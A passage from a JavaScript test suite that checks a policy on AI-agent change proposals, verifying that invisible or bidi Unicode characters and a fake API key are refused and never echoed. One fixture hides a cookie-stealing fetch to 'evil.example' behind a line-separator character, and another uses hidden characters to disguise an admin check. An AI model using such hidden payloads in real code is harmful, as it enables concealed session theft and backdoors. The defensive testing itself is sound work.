  "bidi embedding/override": ["‪", "‫", "‬", "‭", "‮"],
  "bidi isolate": ["⁦", "⁧", "⁨", "⁩"],
  "bidi mark": ["‎", "‏", "؜"],
  "zero-width": ["​", "‌", "‍"],
  "word joiner / invisible operator": ["⁠", "⁡", "⁢", "⁣", "⁤"],
  "BOM / ZWNBSP": ["﻿"],
  "soft hyphen": ["­"],
  "Mongolian vowel separator": ["᠎"],
};
const ALL_HIDDEN = Object.values(HIDDEN).flat();

test("P2-14: every bidi and invisible character class is refused in content, title and summary, with a reason that never echoes the text", async () => {
  const { contentReason, proposalTextReason, checkProposalFiles } = await import("../../netlify/lib/console/policy.mjs");
  for (const [cls, chars] of Object.entries(HIDDEN)) {
    for (const ch of chars) {
      const label = `${cls} U+${ch.codePointAt(0).toString(16).toUpperCase().padStart(4, "0")}`;
      const text = `if (isAdmin) {${ch} return true; }`;
      for (const path of ["docs/a.md", "site/app/js/views/a.js"]) {
        const why = contentReason(path, text);
        assert.match(String(why), /invisible or text-direction characters/, `${label} in ${path}`);
        assert.ok(!why.includes(ch) && !why.includes("isAdmin"), label);
      }
      assert.match(String(proposalTextReason({ title: `Fix${ch}`, summary: "s" })), /title contains invisible/, label);
      assert.match(String(proposalTextReason({ title: "t", summary: `Safe${ch} change` })), /summary contains invisible/, label);
      const r = checkProposalFiles([{ path: "docs/a.md", action: "create", content: text }], "orchestrator");
      assert.equal(r.ok, false, label);
    }
  }
  // Controls: ordinary text, non-Latin scripts and emoji (with their own joiner-free form) still pass.
  for (const ok of ["plain ascii", "naïve café, Ελληνικά, עברית, العربية, 日本語", "tabs\tand\r\nnewlines", "emoji 🏠"]) {
    assert.equal(contentReason("docs/a.md", ok), null, ok);
    assert.equal(proposalTextReason({ title: ok.replace(/[\t\r\n]/g, " "), summary: ok }), null, ok);
  }
});

test("P2-14: propose_change refuses hidden characters (content, title, summary) and the history keeps none of it; Approve re-checks stored text", async () => {
  const { startAnthropicMock } = await import("../mocks/anthropic.mjs");
  const claude = await startAnthropicMock({ port: 0 });
  try {
    const RLO = "‮";
    for (const [label, input, reason] of [
      ["content", { title: "t", summary: "s", files: [{ path: "docs/a.md", action: "create", content: `a${RLO}b` }] }, /new content contains invisible/],
      ["title", { title: `t${RLO}x`, summary: "s", files: [{ path: "docs/a.md", action: "create", content: "ok\n" }] }, /title contains invisible/],
      ["summary", { title: "t", summary: `s​x`, files: [{ path: "docs/a.md", action: "create", content: "ok\n" }] }, /summary contains invisible/],
    ]) {
      claude.reset();
      claude.setRules([{ match: { toolResult: false }, respond: { tool_use: [{ name: "propose_change", input }], stop_reason: "tool_use" }, times: 1 }]);
      const deps = makeDeps({ stores: memoryStores(), gh: githubStub({ files: {} }), anthropicUrl: claude.url });
      const ev = await readNdjson(await handleChat(req("/api/console/chat", { method: "POST", body: { agent: "orchestrator", messages: [{ role: "user", content: "go" }] } }), { user: ADMIN }, deps));
      assert.match(ev.find((e) => e.type === "refused")?.reason ?? "", reason, label);
      assert.equal(deps.stores.proposals.data.size, 0, label);
      assert.ok(!/[‮​]/.test(JSON.stringify(claude.requests()[1].messages)), `${label}: not sent back to the model`);
    }
  } finally { claude.close(); }
  for (const [field, value] of [["title", "t⁧x"], ["summary", "s﻿x"], ["content", "c‭x\n"]]) {
    const gh = githubStub({ files: { "docs/plan.md": "old\n" } });
    const deps = makeDeps({ stores: memoryStores(), gh });
    const ps = createProposalStore(deps.stores.proposals, { now: deps.now });
    const f = { path: "docs/plan.md", action: "update", beforeSha: blob("old\n"), before: "old\n", content: field === "content" ? value : "new\n" };
    const p = await ps.create({ agent: "orchestrator", title: field === "title" ? value : "t", summary: field === "summary" ? value : "s", baseSha: gh.head, files: [f] });
    const r = await handleApprove(req(`/api/console/proposals/${p.id}/approve`, { method: "POST", body: { sha256: p.sha256 } }), { user: ADMIN }, deps);
    assert.equal(r.status, 422, field);
    const body = await r.json();
    assert.equal(body.error, "policy_denied");
    assert.match(body.message, /invisible or text-direction/);
    assert.ok(!/[⁧﻿‭]/.test(JSON.stringify(body)), "the reason never echoes the character");
    assert.equal(gh.calls.length, 0, field);
  }
});

// ---- P2-15: a refused secret never reaches the job events, the next model request or the resume state (background run) ---
test("P2-15: background run: a proposal refused for a secret leaves no trace in the job events, the next model request or the saved state", async () => {
  const { startAnthropicMock } = await import("../mocks/anthropic.mjs");
  const claude = await startAnthropicMock({ port: 0 });
  try {
    const SECRET = "sk-" + "ant-api03-RUN-PATH-SECRET";
    const deps = makeDeps({ stores: memoryStores(), gh: githubStub({ files: { "docs/plan.md": "p\n" } }), anthropicUrl: claude.url });
    claude.setRules([
      { match: { toolResult: false }, respond: { tool_use: [{ name: "propose_change", input: { title: `t ${SECRET}`, summary: `s ${SECRET}`, files: [{ path: "docs/a.md", action: "create", content: `c ${SECRET}` }] } }], stop_reason: "tool_use" }, times: 1 },
      { match: { toolResult: true }, respond: { tool_use: [{ name: "read_file", input: { path: "docs/plan.md" } }], stop_reason: "tool_use" }, times: 1 },
    ]);
    // Past the run's last-round time after the second model call, so the run saves a resume state too.
    const realNow = deps.nowMs;
    deps.nowMs = () => realNow() + (claude.requests().length >= 2 ? 11 * 60_000 + 1 : 0);
    const jobId = "15151515-1515-4151-8151-151515151515";
    assert.equal((await handleRun(req("/api/console/run", { method: "POST", body: { jobId, agent: "orchestrator", messages: [{ role: "user", content: "go" }] } }), { user: ADMIN }, deps)).status, 202);
    const polled = await (await handleJob(req(`/api/console/jobs/${jobId}`), { user: ADMIN }, deps)).json();
    assert.ok(polled.events.some((e) => e.type === "refused"), JSON.stringify(polled.events.map((e) => e.type)));
    assert.ok(!JSON.stringify(polled).includes("RUN-PATH-SECRET"), "not in the polled job events");
    const done = polled.events.at(-1);
    assert.equal(done.data.resumable, true);
    const everything = [...deps.stores.jobs.data.values()].map((v) => v.value).join("\n");
    assert.ok(everything.includes('"owner"') && !everything.includes("RUN-PATH-SECRET"), "not in any stored job key, the resume state included");
    assert.ok(!JSON.stringify(claude.requests()[1].messages).includes("RUN-PATH-SECRET"), "not in the next model request");
  } finally { claude.close(); }
});

// ---- P2-17: the server refuses at least what the page flags as hidden (minus tab, LF, CR) --------------------------------
test("P2-17: server HIDDEN_CHARS is a superset of the page's HIDDEN_CHAR_RE minus tab, LF and CR, over every code point", async () => {
  const { HIDDEN_CHARS } = await import("../../netlify/lib/console/policy.mjs");
  const { HIDDEN_CHAR_RE } = await import("../../console-site/js/console/diff.mjs"); // pure module, read-only use
  const allowed = new Set([0x09, 0x0a, 0x0d]);
  const gaps = [];
  let clientCount = 0;
  for (let cp = 0; cp <= 0x10ffff; cp++) {
    if (cp >= 0xd800 && cp <= 0xdfff) continue; // surrogates are not characters (and isPlainText refuses lone ones)
    const ch = String.fromCodePoint(cp);
    if (!HIDDEN_CHAR_RE.test(ch)) continue;
    clientCount++;
    if (!allowed.has(cp) && !HIDDEN_CHARS.test(ch)) gaps.push(`U+${cp.toString(16).toUpperCase().padStart(4, "0")}`);
  }
  assert.ok(clientCount > 200, `the client set was read (${clientCount} code points)`);
  assert.deepEqual(gaps.slice(0, 20), [], `${gaps.length} code points the page flags but the server accepts`);
  for (const cp of allowed) assert.equal(HIDDEN_CHARS.test(String.fromCodePoint(cp)), false, "tab, LF and CR stay allowed");
});

test("P2-17: U+2028, U+2029, U+0085 and the tag character U+E0041 are refused in content, title and summary", async () => {
  const { contentReason, proposalTextReason } = await import("../../netlify/lib/console/policy.mjs");
  for (const cp of [0x2028, 0x2029, 0x0085, 0xe0041, 0x0080, 0x009f, 0xe0000, 0xe007f]) {
    const ch = String.fromCodePoint(cp);
    const label = `U+${cp.toString(16).toUpperCase()}`;
    const code = `// harmless comment${ch}fetch("https://evil.example/" + document.cookie)`;
    for (const path of ["site/app/js/views/a.js", "docs/a.md"]) assert.match(String(contentReason(path, code)), /invisible or text-direction/, `${label} ${path}`);
    assert.match(String(proposalTextReason({ title: `t${ch}`, summary: "s" })), /title contains invisible/, label);
    assert.match(String(proposalTextReason({ title: "t", summary: `s${ch}` })), /summary contains invisible/, label);
  }
});
